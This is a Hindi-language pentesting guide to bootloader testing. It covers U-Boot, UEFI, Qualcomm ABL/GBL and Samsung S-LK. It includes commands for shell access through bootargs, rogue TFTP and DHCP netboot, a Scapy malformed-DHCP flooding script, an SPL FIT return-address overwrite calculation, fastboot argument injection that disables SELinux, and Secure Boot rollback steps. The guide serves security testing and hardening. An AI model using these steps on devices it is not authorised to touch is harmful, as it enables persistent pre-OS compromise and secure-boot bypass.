# <span class="translation-source-anchor" id="bootloader-testing"></span>बूटलोडर परीक्षण

{{#include ../../banners/hacktricks-training.md}}

डिवाइस के स्टार्टअप कॉन्फ़िगरेशन में बदलाव करने और U-Boot तथा UEFI-क्लास लोडर जैसे बूटलोडर का परीक्षण करने के लिए निम्नलिखित चरण सुझाए जाते हैं। शुरुआती कोड निष्पादन हासिल करने, हस्ताक्षर/रोलबैक सुरक्षा का आकलन करने और रिकवरी या नेटवर्क-बूट पथों का दुरुपयोग करने पर ध्यान दें।

संबंधित: bl2_ext पैचिंग के ज़रिए MediaTek सिक्योर-बूट बायपास:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>U-Boot में तुरंत आज़माए जाने वाले उपाय और एनवायरनमेंट का दुरुपयोग

1. इंटरप्रेटर शेल तक पहुँचें
   - बूट के दौरान, `bootcmd` के निष्पादित होने से पहले U-Boot प्रॉम्प्ट पर जाने के लिए कोई ज्ञात ब्रेक की (अक्सर कोई भी कुंजी, 0, स्पेस या बोर्ड-विशिष्ट "मैजिक" सीक्वेंस) दबाएँ।<sup>[[1]](#references)</sup>

2. बूट की स्थिति और वैरिएबल की जाँच करें
   - उपयोगी कमांड:
     - `printenv` (एनवायरनमेंट डंप करें)
     - `bdinfo` (बोर्ड की जानकारी, मेमोरी पते)
     - `help bootm; help booti; help bootz` (समर्थित कर्नेल बूट विधियाँ)
     - `help ext4load; help fatload; help tftpboot` (उपलब्ध लोडर)

3. रूट शेल पाने के लिए बूट आर्ग्युमेंट में बदलाव करें
   - `init=/bin/sh` जोड़ें, ताकि सामान्य init के बजाय कर्नेल शेल में जाए:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. अपने TFTP सर्वर से नेटबूट करें
   - नेटवर्क कॉन्फ़िगर करें और LAN से कर्नेल/fit इमेज फ़ेच करें:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. एनवायरनमेंट के ज़रिए बदलाव स्थायी करें
   - अगर env स्टोरेज राइट-प्रोटेक्टेड नहीं है, तो आप नियंत्रण को स्थायी बना सकते हैं:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` जैसे वैरिएबल जाँचें, जो फ़ॉलबैक पथों को प्रभावित करते हैं। गलत तरीके से कॉन्फ़िगर किए गए मान शेल में बार-बार प्रवेश का अवसर दे सकते हैं।

6. डिबग/असुरक्षित सुविधाएँ जाँचें
   - इनकी तलाश करें: `bootdelay` > 0, `autoboot` अक्षम होना, अप्रतिबंधित `usb start; fatload usb 0:1 ...`, सीरियल के ज़रिए `loady`/`loads` करने की क्षमता, अविश्वसनीय मीडिया से `env import`, और हस्ताक्षर जाँच के बिना लोड किए गए कर्नेल/रैमडिस्क।

7. U-Boot इमेज/सत्यापन परीक्षण
   - अगर प्लेटफ़ॉर्म FIT इमेज के साथ सिक्योर/वेरिफ़ाइड बूट का दावा करता है, तो बिना हस्ताक्षर वाली और छेड़छाड़ की गई—दोनों तरह की इमेज आज़माएँ:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` का न होना या पुराने `verify=n` जैसा व्यवहार अक्सर मनमाने पेलोड को बूट करने की अनुमति देता है।
   - सिर्फ़ अनुमति/अस्वीकृति के नतीजे तक न रुकें: FIT पर हालिया शोध से पता चला कि सत्यापन प्रक्रिया स्वयं प्री-ऑथ हमले की सतह हो सकती है। बाहरी रूप से संग्रहीत FIT डेटा (`data-offset`, `data-position`, `data-size`), हस्ताक्षरित कॉन्फ़िगरेशन चयन, `loadables`, और ओवरले / `extra-conf` हैंडलिंग के नकारात्मक परीक्षण करें।
   - यदि आपके पास मेल खाता सोर्स ट्री है, तो असली हार्डवेयर को छूने से पहले U-Boot sandbox में FIT सत्यापन व्यवहार को दोहराने का तेज़ तरीका है `test/vboot/vboot_test.sh`।<sup>[[10]](#references)</sup>

8. स्टैंडर्ड बूट (`bootstd`), `extlinux`, और स्क्रिप्ट बूटफ़्लो
   - आधुनिक U-Boot बिल्ड में, `bootcmd` अक्सर स्टैंडर्ड बूट के चारों ओर केवल एक रैपर होता है। इसका अर्थ है कि लिखने योग्य मीडिया, PXE, या SPI फ़्लैश वास्तविक ट्रस्ट बाउंड्री बन सकते हैं, भले ही दिखाई देने वाला एनवायरनमेंट हानिरहित लगे।
   - `extlinux` bootmeth, `/` और `/boot` के अंतर्गत `extlinux/extlinux.conf` खोजता है; स्क्रिप्ट bootmeth पहले `boot.scr.uimg` और फिर `boot.scr` खोजता है। नेटवर्क बूट पर, स्क्रिप्ट फ़ाइलनाम `boot_script_dhcp` से आ सकता है।
   - ट्रायेज के उपयोगी कमांड:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - जाँचने योग्य दुरुपयोग के मामले: `boot_targets` में पहले आने वाला हमलावर-नियंत्रित USB/SD मीडिया, लिखने योग्य `/boot/extlinux/extlinux.conf`, `boot.scr` उपलब्ध कराने वाला धोखेबाज़ TFTP, या `script_offset_f` के ज़रिए SPI-आधारित स्क्रिप्ट निष्पादन।
   - यदि प्लेटफ़ॉर्म FIT सत्यापन पर निर्भर करता है, तो सुनिश्चित करें कि कॉन्फ़िगरेशन पर कॉन्फ़िगरेशन स्तर पर हस्ताक्षर किए गए हों, न कि केवल हर इमेज पर; `required-mode=all`, किसी भी एक आवश्यक कुंजी को स्वीकार करने से अधिक मज़बूत है।

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>SPL द्वारा बाहरी FIT डेटा को सत्यापन से पहले कॉपी किया जाना

SPL FIT लोडिंग में, कॉन्फ़िगरेशन हस्ताक्षर अक्षुण्ण होने से बाहरी पेलोड मेटाडेटा सुरक्षित नहीं हो जाता। U-Boot, `data-position`, `data-offset`, और `data-size` को हस्ताक्षरित कॉन्फ़िगरेशन प्रॉपर्टीज़ से बाहर रखता है। प्रभावित `load_simple_fit()` पथों में, SPL इन फ़ील्ड से स्रोत ऑफ़सेट और कॉपी लंबाई निकालता है, फिर इमेज हैश जाँचने `info->read()` **से पहले** कॉल करता है। इसलिए लिखने योग्य बूट मीडिया पर तैयार की गई FIT फ़ाइल, हस्ताक्षर में जालसाज़ी किए बिना RAM को ओवरराइट कर सकती है। हस्ताक्षरित `load` प्रॉपर्टी सामान्यतः गंतव्य तय करती है, इसलिए पहले पता करें कि क्या अत्यधिक लंबी कॉपी उस पते से स्टैक या अन्य नियंत्रण डेटा तक पहुँच सकती है।<sup>[[15]](#references)[[16]](#references)</sup>

फ़्लैश रीड मान लेने के बजाय बोर्ड के वास्तविक लोडर और मेमोरी मैप का पता लगाएँ: प्रदर्शित RAM लोडर `spl_ram_load_read()` और `memcpy()` तक पहुँचा। कॉल साइट पर, `fit_offset` और रीडर द्वारा जोड़ा गया कोई FIT बेस पता, लोडर की ब्लॉक लंबाई (`spl_get_bl_len(info)`), फ़ोर्क-विशिष्ट कोई भी अलाइनमेंट, परिणामी `read_offset` और ट्रांसफ़र `size`, गंतव्य `src_ptr`, तथा सहेजे गए रिटर्न-एड्रेस का स्थान दर्ज करें। जाँचें कि क्या कोई सन्निहित मैप किया गया स्रोत क्षेत्र आवश्यक कॉपी दूरी को कवर करता है, क्या वह गंतव्य के साथ ओवरलैप होता है, और क्या स्रोत स्थान के बाइट हमलावर-नियंत्रित FIT डेटा के भीतर किसी पॉइंटर की आपूर्ति कर सकते हैं। यदि पूरा पॉइंटर लोडर की अलाइनमेंट बाधाओं को पूरा नहीं कर सकता, तो सामान्य [आंशिक रिटर्न-एड्रेस ओवरराइट तकनीक](../../binary-exploitation/stack-overflow/ret2win/) लागू होती है।<sup>[[16]](#references)</sup>

शोधकर्ताओं के 32-बिट AST2600 परीक्षण बिल्ड में, `src_ptr` का मान `0x80001000` था और `memcpy` का सहेजा गया रिटर्न एड्रेस `0x902ffe24` पर था। उन्होंने OpenBMC की स्टैक प्लेसमेंट और अलाइनमेंट हेल्पर के साथ संशोधित अपस्ट्रीम बिल्ड का उपयोग किया: RAM रीडर ने `0x10000` का FIT बेस जोड़ा, और उन हेल्परों ने स्रोत ऑफ़सेट को `ARCH_DMA_MINALIGN` (64 बाइट) तक नीचे की ओर पूर्णांकित किया। `0x902fffe4` पर मौजूद एक उपयोगी लिटिल-एंडियन पॉइंटर और एक बाइट कम पर समाप्त हुई कॉपी ने सहेजे गए रिटर्न एड्रेस के केवल निचले तीन बाइट बदले, जिससे उसका ज्ञात शून्य उच्च बाइट जस का तस रहा। इसके बजाय, अपस्ट्रीम RAM लोडर एक बाइट की ब्लॉक लंबाई इस्तेमाल करता है, इसलिए यह 64-बाइट अलाइनमेंट और आंशिक-ओवरराइट उपाय SPL की सामान्य आवश्यकताएँ नहीं हैं। हर बिल्ड के लिए पतों, लोडर ब्लॉक लंबाई और कॉपी विस्तार की फिर से गणना करें। नीचे दी गई मूल गणना में, `fit_offset` RAM रीडर द्वारा जोड़े गए प्रभावी FIT बेस को दर्शाता है, ज़रूरी नहीं कि वह `load_simple_fit()` को दिया गया आर्ग्युमेंट हो।<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

अपस्ट्रीम फ़िक्स `info->read()` से पहले रॉ `data-size` और **ब्लॉक-अलाइन** ट्रांसफ़र साइज़, दोनों की सीमा तय करता है। इसका ओवरले पाथ वास्तविक बफ़र क्षमता का उपयोग करता है, जबकि अन्य कॉलर `CONFIG_SYS_BOOTM_LEN` का इस्तेमाल करते हैं, जो केवल एक ढीली ऊपरी सीमा है—इस बात का प्रमाण नहीं कि डेस्टिनेशन में उतनी खाली मेमोरी उपलब्ध है। वेंडर फ़ोर्क का आकलन करते समय, पुष्टि करें कि ये जाँचें मौजूद हैं और अनुमत कॉपी रेंज की तुलना बोर्ड के वास्तविक SPL स्टैक और आरक्षित क्षेत्रों से करें।<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>नेटवर्क-बूट सतह (DHCP/PXE) और दुष्ट सर्वर

9. PXE/DHCP पैरामीटर फ़ज़िंग
   - U-Boot के पुराने BOOTP/DHCP हैंडलिंग में मेमोरी-सुरक्षा संबंधी समस्याएँ रही हैं। उदाहरण के लिए, CVE‑2024‑42040 में गढ़े हुए DHCP रिस्पॉन्स के ज़रिए मेमोरी डिस्क्लोज़र का वर्णन है, जिनसे U-Boot मेमोरी के बाइट्स नेटवर्क पर वापस लीक हो सकते हैं।<sup>[[4]](#references)</sup> DHCP/PXE कोड पाथ को बहुत लंबे/सीमा-विशेष मानों (ऑप्शन 67 bootfile-name, वेंडर ऑप्शंस, file/servername फ़ील्ड) के साथ जाँचें और देखें कि सिस्टम हैंग होता है या डेटा लीक करता है।
   - नेटबूट के दौरान बूट पैरामीटर पर दबाव डालने के लिए Scapy का एक न्यूनतम स्निपेट:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - यह भी जाँचें कि PXE फ़ाइलनाम फ़ील्ड, OS-साइड प्रोविज़निंग स्क्रिप्ट से जुड़ने पर, बिना सैनिटाइज़ किए शेल/लोडर लॉजिक तक तो नहीं पहुँचते।

10. दुष्ट DHCP सर्वर से कमांड इंजेक्शन की जाँच
   - एक दुष्ट DHCP/PXE सेवा सेट अप करें और फ़ाइलनाम या ऑप्शंस फ़ील्ड में अक्षर डालकर देखें कि क्या वे बूट चेन के बाद के चरणों में कमांड इंटरप्रेटर तक पहुँचते हैं। Metasploit का DHCP auxiliary, `dnsmasq` या कस्टम Scapy स्क्रिप्ट इसके लिए कारगर हैं। पहले लैब नेटवर्क को अलग-थलग करना सुनिश्चित करें।

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>SoC ROM रिकवरी मोड, जो सामान्य बूट को ओवरराइड करते हैं

कई SoC में BootROM का "लोडर" मोड होता है, जो फ़्लैश इमेज अमान्य होने पर भी USB/UART के ज़रिए कोड स्वीकार करता है। यदि सिक्योर-बूट फ़्यूज़ नहीं उड़ाए गए हैं, तो इससे चेन के बहुत शुरुआती चरण में मनमाना कोड चलाया जा सकता है।

- NXP i.MX (सीरियल डाउनलोड मोड)
  - टूल: `uuu` (mfgtools3) या `imx-usb-loader`।
  - उदाहरण: RAM से कस्टम U-Boot भेजने और चलाने के लिए `imx-usb-loader u-boot.imx`।
- Allwinner (FEL)
  - टूल: `sunxi-fel`।
  - उदाहरण: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` या `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`।
- Rockchip (MaskROM)
  - टूल: `rkdeveloptool`।
  - उदाहरण: लोडर स्टेज करने और कस्टम U-Boot अपलोड करने के लिए `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin`।

जाँचें कि डिवाइस के सिक्योर-बूट eFuses/OTP प्रोग्राम किए गए हैं या नहीं। यदि नहीं, तो BootROM डाउनलोड मोड अक्सर SRAM/DRAM से सीधे आपका फ़र्स्ट-स्टेज पेलोड चलाकर उच्च-स्तरीय (U-Boot, कर्नेल, rootfs) किसी भी सत्यापन को बायपास कर देते हैं।

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>UEFI/PC-क्लास बूटलोडर: त्वरित जाँचें

11. ESP के साथ छेड़छाड़, रोलबैक और कुंजी-नामांकन परीक्षण
   - EFI System Partition (ESP) को माउंट करें और लोडर घटकों की जाँच करें: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, विक्रेता के लोगो के पाथ।
   - जहाँ संभव हो, OS से Secure Boot की स्थिति और कुंजी डेटाबेस डंप करें:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - यदि प्लेटफ़ॉर्म Setup Mode में है, बिना प्रमाणीकरण के कुंजी नामांकन स्वीकार करता है, या परीक्षण/डिफ़ॉल्ट Platform Key (PKfail वर्ग) के साथ आता है, तो स्थानीय एडमिन या भौतिक हमलावर अपनी KEK/db कुंजियाँ नामांकित कर सकता है और मनमानी EFI बाइनरी बूट करते हुए Secure Boot को “सक्षम” दिखा सकता है।<sup>[[3]](#references)</sup>
   - यदि Secure Boot निरस्तीकरण (dbx) अद्यतन नहीं हैं, तो पुराने या ज्ञात कमज़ोरियों वाले हस्ताक्षरित बूट घटकों से बूट करने का प्रयास करें। यदि प्लेटफ़ॉर्म अब भी पुराने shim/bootmanager पर भरोसा करता है, तो अक्सर स्थायित्व पाने के लिए ESP से अपना कर्नेल या `grub.cfg` लोड किया जा सकता है।
   - Windows पर, पैच किए गए होस्ट भी कमज़ोरियों वाले हस्ताक्षरित बूट मैनेजर स्वीकार कर सकते हैं, यदि फर्मवेयर `dbx` में `Microsoft Windows Production PCA 2011` हस्ताक्षरकर्ता मौजूद न हो, जैसा कि BlackX में देखा गया है।<sup>[[13]](#references)[[14]](#references)</sup> Baton Drop-शैली का बायपास हमलावर का MOK नामांकित कर सकता है; इसके बाद वैध shim उस कुंजी से हस्ताक्षरित EFI पेलोड को बाद के बूटों पर लोड कर सकता है।<sup>[[12]](#references)[[13]](#references)</sup> बाद में पुराने Windows हस्ताक्षरकर्ता को निरस्त करने से नामांकित MOK नहीं हटता, इसलिए shim-आधारित रास्ता बना रह सकता है, यदि उस shim पर भरोसा बना रहे।<sup>[[12]](#references)</sup>
   - किसी अधिकृत UEFI मशीन पर इस रोलबैक पथ का परीक्षण करने से पहले, केवल Windows अपडेट इतिहास नहीं, बल्कि **प्रभावी फर्मवेयर निरस्तीकरण स्थिति** जाँचें।<sup>[[13]](#references)[[14]](#references)</sup> Microsoft `dbx` में 2011 हस्ताक्षरकर्ता की जाँच के लिए यह केवल-पढ़ने योग्य, उन्नत PowerShell जाँच देता है:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` केवल एक सुराग है: पुनर्प्राप्त की जा सकने वाली लैब में विशिष्ट हस्ताक्षरित बूट घटक और अन्य निरस्तीकरणों की पुष्टि करें।<sup>[[12]](#references)[[14]](#references)</sup> रजिस्ट्री का लंबित अपडेट या समाप्त हो चुका हस्ताक्षर प्रमाणपत्र, पूर्ण किए गए `dbx` निरस्तीकरण के बराबर नहीं है।<sup>[[13]](#references)[[14]](#references)</sup>

12. पुराने shim / SBAT / dbx निरस्तीकरण का परीक्षण
   - पुराने Microsoft-हस्ताक्षरित shim और विक्रेता के फ़ोर्क, यदि निरस्तीकरण पुराने हों, तो अब भी BYOVD-शैली के बूटकिट का रास्ता बन सकते हैं। एक पृथक लैब में ऐतिहासिक रूप से कमज़ोरियों वाला shim ESP पर रखें और अपना `grubx64.efi` या कर्नेल चेनलोड करने का प्रयास करें।<sup>[[11]](#references)</sup>
   - त्वरित प्राथमिक जाँच:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - यदि निरस्तीकरण सूची में होने के बावजूद shim चलता है, तो फर्मवेयर/OS के `dbx` अपडेट पुराने हैं या वह ऐसे फ़ोर्क किए गए लोडर पर भरोसा करता है, जिसे अपस्ट्रीम SBAT सुरक्षा कभी मिली ही नहीं।

13. बूट लोगो पार्सिंग की खामियाँ (LogoFAIL वर्ग)
   - कई OEM/IBV फर्मवेयर में DXE की इमेज-पार्सिंग खामियाँ थीं, जो बूट लोगो को प्रोसेस करती हैं। यदि कोई हमलावर विक्रेता-विशिष्ट पाथ (जैसे, `\EFI\<vendor>\logo\*.bmp`) के अंतर्गत ESP पर बनाई गई खास इमेज रख सके और रीबूट कर सके, तो Secure Boot सक्षम होने पर भी शुरुआती बूट के दौरान कोड निष्पादन संभव हो सकता है। जाँचें कि प्लेटफ़ॉर्म उपयोगकर्ता द्वारा दिए गए लोगो स्वीकार करता है या नहीं और OS से उन पाथ पर लिखना संभव है या नहीं।<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Android/Qualcomm ABL + GBL (Android 16) में भरोसे की कमियाँ

Android 16 के उन डिवाइसों पर जो **Generic Bootloader Library (GBL)** लोड करने के लिए Qualcomm के ABL का उपयोग करते हैं, पुष्टि करें कि ABL `efisp` पार्टीशन से लोड किए जाने वाले UEFI ऐप को **प्रमाणित** करता है या नहीं। यदि ABL केवल UEFI ऐप की **मौजूदगी** जाँचता है और हस्ताक्षरों का सत्यापन नहीं करता, तो `efisp` में लिखने की क्षमता बूट के समय **OS-पूर्व अहस्ताक्षरित कोड निष्पादन** का रास्ता बन जाती है।<sup>[[6]](#references)[[7]](#references)</sup>

व्यावहारिक जाँचें और दुरुपयोग के रास्ते:

- **efisp लिखने का प्रिमिटिव**: आपको `efisp` में एक कस्टम UEFI ऐप लिखने का तरीका चाहिए (रूट/विशेषाधिकार प्राप्त सेवा, OEM ऐप बग, रिकवरी/फास्टबूट पथ)। इसके बिना, GBL लोडिंग की कमी तक सीधे पहुँचना संभव नहीं है।<sup>[[6]](#references)</sup>
- **fastboot OEM आर्ग्युमेंट इंजेक्शन** (ABL बग): कुछ बिल्ड `fastboot oem set-gpu-preemption` में अतिरिक्त टोकन स्वीकार करते हैं और उन्हें कर्नेल cmdline के अंत में जोड़ देते हैं। इसका उपयोग SELinux को permissive करने के लिए किया जा सकता है, जिससे संरक्षित पार्टिशन में लिखना संभव होता है:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  अगर डिवाइस पैच किया गया है, तो कमांड को अतिरिक्त आर्ग्युमेंट अस्वीकार कर देने चाहिए।<sup>[[5]](#references)[[6]](#references)</sup>
- **स्थायी फ़्लैग के ज़रिए बूटलोडर अनलॉक करना**: बूट-स्टेज पेलोड स्थायी अनलॉक फ़्लैग (जैसे, `is_unlocked=1`, `is_unlocked_critical=1`) बदल सकता है, ताकि OEM सर्वर/अनुमोदन की शर्तों के बिना `fastboot oem unlock` का अनुकरण किया जा सके। अगले रीबूट के बाद यह बदलाव स्थायी रहता है।<sup>[[6]](#references)</sup>

रक्षा/प्रारंभिक जाँच संबंधी नोट्स:

- पुष्टि करें कि ABL, `efisp` से लिए गए GBL/UEFI पेलोड पर हस्ताक्षर सत्यापन करता है या नहीं। अगर नहीं, तो `efisp` को उच्च-जोखिम वाला पर्सिस्टेंस क्षेत्र मानें।
- जाँचें कि ABL fastboot OEM हैंडलर को **आर्ग्युमेंट की संख्या सत्यापित करने** और अतिरिक्त टोकन अस्वीकार करने के लिए पैच किया गया है या नहीं।<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Samsung S-LK कंप्रेस्ड-डाउनलोड कॉलबैक ओवरराइट और KEY2 फ़्यूज़िंग

S-LK PoC, Exynos `s5e8825` और `s5e9925` के लिए यह स्थानीय USB पथ लागू करता है; केवल मॉडल का नाम संगतता तय करने के लिए पर्याप्त नहीं है।<sup>[[17]](#references)</sup> यह Odin डाउनलोड प्रोटोकॉल के ज़रिए एक लोडर को स्टेज करता है, कंप्रेस्ड-डाउनलोड आउटपुट को तब तक आगे बढ़ाता है जब तक USB रिस्पॉन्स कॉलबैक तक पहुँचना संभव न हो जाए, और उस कॉलबैक को स्टेज किए गए कोड के एक पॉइंटर से बदल देता है।<sup>[[19]](#references)</sup> इसका रिज़ॉल्वर कॉलबैक, बफ़र लेआउट, ब्लॉक-I/O रूटीन और एक्ज़ीक्यूटेबल मैपिंग को दी गई LK इमेज से निकालता है और अप्रत्याशित लेआउट को अस्वीकार करता है, लेकिन यह पुष्टि नहीं कर सकता कि डिवाइस पर वही इमेज चल रही है।<sup>[[18]](#references)</sup> बिना फ़्यूज़ वाले BootROM डाउनलोड पथ से अलग, यह तरीका पहले चल रहे बूटलोडर के भीतर कोड एक्ज़ीक्यूशन हासिल करता है और फिर उसकी ट्रस्ट स्थिति बदलता है।<sup>[[19]](#references)[[21]](#references)</sup>

मिलते-जुलते स्टॉक बूटलोडर आर्काइव और डिवाइस PIT का उपयोग करें, साथ ही `sign_bl.py` के लिए अपेक्षित साइनिंग सामग्री भी रखें।<sup>[[20]](#references)</sup> साइनर लिखने से पहले BL/PIT के उत्पाद की पहचान और पार्टिशन के आकार जाँचता है री-साइन किए गए आउटपुट।<sup>[[20]](#references)</sup> साइनिंग वर्कफ़्लो का उपयोग करने से पहले Cargo से रिपॉज़िटरी का Rust Android resigner बिल्ड करें।<sup>[[17]](#references)</sup> बिल्ड स्क्रिप्ट ऑफ़सेट रिज़ॉल्वर चलाती है और अपने लोडर के लिए बूटलोडर और PIT पैकेज करती है; किसी दूसरे बिल्ड के ऑफ़सेट या बंडल का दोबारा उपयोग न करें।<sup>[[22]](#references)</sup> Odin मोड में फ़ोन तक libusb की पहुँच होने पर, दस्तावेज़ित वर्कफ़्लो यह है:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

लोडर बंडल और PIT मैपिंग की पुष्टि करता है, Secure Boot KEY2 लिखने और सक्रिय करने के लिए OTP सेवा को कॉल करता है, फिर रीड-बैक हैश जाँच के साथ LK ब्लॉक-I/O रूटीन के ज़रिए बूटलोडर इमेज और PIT फ़्लैश करता है।<sup>[[21]](#references)</sup> **फ़्यूज़ ऑपरेशन फ़्लैशिंग से पहले होता है**: बाद में फ़्लैश की कोई त्रुटि, पूरी तरह मेल खाने वाली इमेजों के सेट के बिना ट्रस्ट स्थिति को बदला हुआ छोड़ सकती है।<sup>[[21]](#references)</sup> इसे रिकवरी की दृष्टि से संवेदनशील बूट-चेन ऑपरेशन मानें, दूसरे Samsung प्लेटफ़ॉर्म के लिए सामान्य प्रयोजन वाला अनलॉक नहीं।<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>हार्डवेयर संबंधी सावधानी

शुरुआती बूट के दौरान SPI/NAND फ़्लैश के साथ काम करते समय सावधानी बरतें (जैसे, रीड बायपास करने के लिए पिनों को ग्राउंड करना) और हमेशा फ़्लैश की डेटाशीट देखें। गलत समय पर किए गए शॉर्ट से डिवाइस या प्रोग्रामर खराब हो सकता है।

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>नोट्स और अतिरिक्त सुझाव

- पर्यावरण ब्लॉब को RAM और स्टोरेज के बीच ले जाने के लिए `env export -t ${loadaddr}` और `env import -t ${loadaddr}` आज़माएँ; कुछ प्लेटफ़ॉर्म बिना प्रमाणीकरण के रिमूवेबल मीडिया से env इंपोर्ट करने की अनुमति देते हैं।
- Linux-आधारित उन सिस्टमों में पर्सिस्टेंस के लिए जो `extlinux.conf` के ज़रिए बूट होते हैं, बूट पार्टिशन पर `APPEND` लाइन में बदलाव करना (ताकि `init=/bin/sh` या `rd.break` इंजेक्ट हो) अक्सर पर्याप्त होता है, बशर्ते हस्ताक्षर जाँच लागू न हो।
- यदि लक्ष्य dual-slot / A/B अपडेट का उपयोग करता है, तो anti-rollback और slot-desync तकनीकों की समीक्षा [फ़र्मवेयर विश्लेषण के अवलोकन](README.md) में करें, ताकि बूटलोडर से बाहर updater-only भरोसे की कमियाँ छूट न जाएँ।
- यदि userland `fw_printenv/fw_setenv` उपलब्ध कराता है, तो सत्यापित करें कि `/etc/fw_env.config` वास्तविक env स्टोरेज से मेल खाता है। गलत कॉन्फ़िगर किए गए ऑफ़सेट आपको गलत MTD क्षेत्र को पढ़ने/लिखने दे सकते हैं।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [फ़र्मवेयर सुरक्षा परीक्षण कार्यप्रणाली](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [LogoFAIL की खोज: सिस्टम बूट के दौरान इमेज पार्सिंग के खतरे](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: अविश्वसनीय Platform Keys, UEFI इकोसिस्टम में Secure Boot को कमज़ोर करती हैं](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [CVE-2024-42040 का विवरण](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [पहले ही रोक दिया गया: दो अस्वच्छीकृत स्ट्रिंग के ज़रिए Xiaomi को अनलॉक करना](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Qualcomm Snapdragon 8 Elite GBL एक्सप्लॉइट से हमलावर बूटलोडर अनलॉक कर सकते हैं](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Generic Bootloader (GBL) आर्किटेक्चर](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: अविश्वसनीय इनपुट को kernel cmdline तक पहुँचने से रोकना](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: set-hw-fence-value कमांड के लिए जाँच जोड़ना](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [बूट के लिए अनुपयुक्त: U-Boot के FIT हस्ताक्षर सत्यापन को तोड़ना](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [कमज़ोरी संबंधी सूचना VU#616257 - Microsoft द्वारा हस्ताक्षरित UEFI shim बूटलोडर, Secure Boot बायपास के प्रति संवेदनशील](https://kb.cert.org/vuls/id/616257)
- [12] [BlackLotus UEFI bootkit: मिथक की पुष्टि](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
